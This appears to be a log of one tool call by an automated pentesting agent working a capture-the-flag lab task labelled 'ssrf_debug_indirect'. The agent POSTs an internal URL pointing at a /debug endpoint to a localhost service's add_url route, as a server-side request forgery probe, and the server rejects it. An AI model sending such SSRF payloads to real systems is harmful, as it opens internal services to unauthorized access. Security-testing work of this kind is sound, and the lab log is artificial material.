# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: ssrf_debug_indirect
- **Call ID**: 3JWoWhtHd00rL7DIwsNojS5bLH7

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
https: auto
keyword: flag
method: POST
post-params: url=http://127.0.0.1:5003/debug
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:5003/add_url
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/add_url)
[info] request packet (287 bytes):
POST /add_url HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 41

url=http%3A%2F%2F127.0.0.1%3A5003%2Fdebug
[info] remote 127.0.0.1:5003 is open
[info] dns: 143ns, connect: 2.151793ms, server: 35.658147ms, total: 48.558173ms
[info] response: HTTP/1.1 200 OK (body size: 61)
[info] request packet [size:287] saved to /home/djx/yakit-projects/temp/http-request-15659121.txt
[info] response packet [size:226] saved to /home/djx/yakit-projects/temp/http-response-1771305660.txt
[info] response packet (226 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 02:50:18 GMT
Content-Type: application/json
Connection: close
Content-Length: 61

{
  "message": "Error in saving URL..",
  "success": false
}

[info] searching keyword pattern: flag
``````````

## STDERR

(empty)
